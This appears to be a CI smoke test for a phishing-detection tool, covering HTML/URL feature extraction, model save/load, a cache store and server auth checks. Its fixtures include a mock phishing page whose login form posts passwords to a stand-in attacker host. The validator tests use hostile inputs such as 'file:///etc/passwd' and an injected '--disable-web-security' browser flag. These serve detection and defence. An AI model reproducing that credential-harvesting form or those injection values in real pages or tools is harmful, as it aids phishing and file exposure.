"""Fast, offline smoke test for the phishing agent (used by CI).

Verifies the feature extractor and the model's forward/save/load wiring without
downloading pretrained weights or the 36 GB dataset. A tiny randomly-initialised
transformer encoder is injected so the whole path exercises real code.

Run: ``python smoke_test.py``
"""

from __future__ import annotations

import sys
import tempfile
from pathlib import Path

import features as feat

SAMPLE_HTML = (
    "<html><head><title>Verify your account</title>"
    "<link rel='icon' href='/favicon.ico'>"
    "<meta http-equiv='refresh' content='0;url=http://evil.example'></head>"
    "<body><h1>Please login</h1>"
    "<form action='http://attacker.test/steal'>"
    "<input type='password' name='pw'><input type='text' name='u'></form>"
    "<a href='http://other.example'>x</a><a href='/local'>y</a>"
    "<img src='a.png'><script src='http://cdn.thirdparty.test/a.js'></script>"
    "<script>eval(atob('AAAA'))</script></body></html>"
)
SAMPLE_URL = "http://paypal.secure-login.evil.example/verify?id=1&x=2"


def test_features() -> None:
    out = feat.extract(SAMPLE_URL, SAMPLE_HTML)
    assert out["text"].startswith("URL:"), "text should be URL-prefixed"
    vec = out["feature_vector"]
    assert len(vec) == feat.NUM_FEATURES, "vector length mismatch"
    f = out["features"]
    assert f["num_password_inputs"] == 1.0
    assert f["num_external_forms"] >= 1.0
    assert f["has_meta_refresh"] == 1.0
    assert f["has_favicon"] == 1.0
    assert f["is_https"] == 0.0
    assert f["suspicious_token_count"] >= 2.0  # paypal, secure, login, verify
    assert f["num_external_scripts"] >= 1.0
    assert f["obfuscation_hits"] >= 1.0  # eval( / atob(
    # Empty inputs must not crash and must give a zero-length vector of features.
    empty = feat.extract("", "")
    assert len(empty["feature_vector"]) == feat.NUM_FEATURES
    print("[ok] feature extraction")


def test_model_forward() -> None:
    try:
        import torch
        from transformers import DistilBertConfig, DistilBertModel
    except Exception as exc:  # torch/transformers not installed
        print(f"[skip] model forward ({exc})")
        return

    import model as modelmod

    tiny_cfg = DistilBertConfig(
        vocab_size=64, dim=32, hidden_dim=64, n_layers=1, n_heads=2,
        max_position_embeddings=64,
    )
    encoder = DistilBertModel(tiny_cfg)

    net = modelmod.HybridPhishModel(
        model_name="tiny-test", num_features=feat.NUM_FEATURES,
        mlp_hidden=16, dropout=0.1, encoder=encoder,
    )
    net.eval()

    bs, seqlen = 4, 10
    input_ids = torch.randint(0, 64, (bs, seqlen))
    attn = torch.ones(bs, seqlen, dtype=torch.long)
    features = torch.randn(bs, feat.NUM_FEATURES)
    logits = net(input_ids, attn, features)
    assert logits.shape == (bs, 2), f"unexpected logits shape {logits.shape}"
    print("[ok] model forward pass")

    # save/load round-trip using a stub tokenizer.
    class _StubTok:
        def save_pretrained(self, d):
            Path(d, "tokenizer_stub.txt").write_text("ok", encoding="utf-8")

    with tempfile.TemporaryDirectory() as tmp:
        out_dir = Path(tmp) / "best"
        modelmod.save(net, _StubTok(), out_dir)
        assert (out_dir / "model.pt").exists()
        assert (out_dir / "meta.json").exists()
        assert (out_dir / "config.json").exists()

        # Offline architecture build (no hub) for packaged inference.
        enc = modelmod.build_encoder("distilbert-base-uncased", model_dir=out_dir)
        assert enc is not None
        enc2 = modelmod.build_encoder("distilbert-base-uncased", model_dir=None)
        assert enc2 is not None

        # Default-arg trap: load()/from_pretrained must not freeze MODEL_DIR
        # at import time (packaged Win/macOS/Linux install updates config later).
        import inspect

        assert inspect.signature(modelmod.load).parameters["model_dir"].default is None
        assert (
            inspect.signature(modelmod.Predictor.from_pretrained).parameters["model_dir"].default
            is None
        )
        assert (out_dir / "meta.json").is_file()
    print("[ok] model save round-trip + offline encoder build")


def test_store_overrides_and_cache() -> None:
    from store import Store

    with tempfile.TemporaryDirectory() as tmp:
        db = Path(tmp) / "t.sqlite3"
        store = Store(path=db, cache_ttl_seconds=3600)
        url = "https://bank.example/login"
        html = "<html><body>hello</body></html>"

        assert store.lookup_override(url) is None
        ov = store.add_override(url, verdict="safe", scope="origin")
        assert ov["key"] == "https://bank.example"
        hit = store.lookup_override(url)
        assert hit is not None and hit["verdict"] == "safe"

        assert store.cache_get(url, html) is None
        store.cache_put(url, html, "phishing", 0.1, [{"text": "x", "strength": "low", "direction": "risky"}])
        cached = store.cache_get(url, html)
        assert cached is not None and cached["prediction"] == "phishing"
        # Content change must miss.
        assert store.cache_get(url, html + "!") is None

        assert store.remove_override(ov["id"])
        assert store.lookup_override(url) is None
        assert store.cache_clear() >= 1
    print("[ok] overrides + disk cache")


def test_auth_and_launch_validation() -> None:
    import os
    import tempfile as tf

    # Isolate token file from the developer's real data dir.
    with tf.TemporaryDirectory() as tmp:
        os.environ["TRUSTABLE_DATA_DIR"] = tmp
        import importlib

        import auth
        import browsers

        importlib.reload(auth)

        token = auth.get_or_create_token()
        assert token and len(token) >= 16
        assert (Path(tmp) / "api_token").is_file()

        from flask import Flask

        import server

        importlib.reload(server)
        client = server.app.test_client()

        # Mutating / sensitive routes reject missing token.
        r = client.post("/overrides", json={"url": "https://evil.example", "verdict": "safe"})
        assert r.status_code == 401, r.status_code

        r = client.post(
            "/overrides",
            json={"url": "https://ok.example", "verdict": "safe"},
            headers={auth.TOKEN_HEADER: token},
        )
        assert r.status_code == 201, r.get_json()

        # Launch URL validation
        ok, _ = browsers.validate_launch_url("https://example.com")
        assert ok
        bad, err = browsers.validate_launch_url("file:///etc/passwd")
        assert not bad and "scheme" in err
        bad2, _ = browsers.validate_launch_url("--disable-web-security")
        assert not bad2

        # Session endpoint is loopback-only (test client is typically 127.0.0.1)
        s = client.get("/session")
        assert s.status_code == 200
        assert s.get_json().get("token") == token

        # CORS must not echo *
        health = client.get("/health", headers={"Origin": "https://evil.example"})
        assert health.headers.get("Access-Control-Allow-Origin") != "*"
        assert "Access-Control-Allow-Private-Network" not in health.headers
        body = health.get_json() or {}
        assert "model_ready" in body

        status = client.get("/model/status")
        assert status.status_code == 200
        st = status.get_json() or {}
        assert "ready" in st and "expected_sha256" in st

        # Install without a file / path is a 400 (auth still required).
        bad = client.post("/model/install", headers={auth.TOKEN_HEADER: token})
        assert bad.status_code == 400, bad.status_code

    print("[ok] auth + launch validation")


def main() -> int:
    test_features()
    test_model_forward()
    test_store_overrides_and_cache()
    test_auth_and_launch_validation()
    print("\nAll smoke tests passed.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
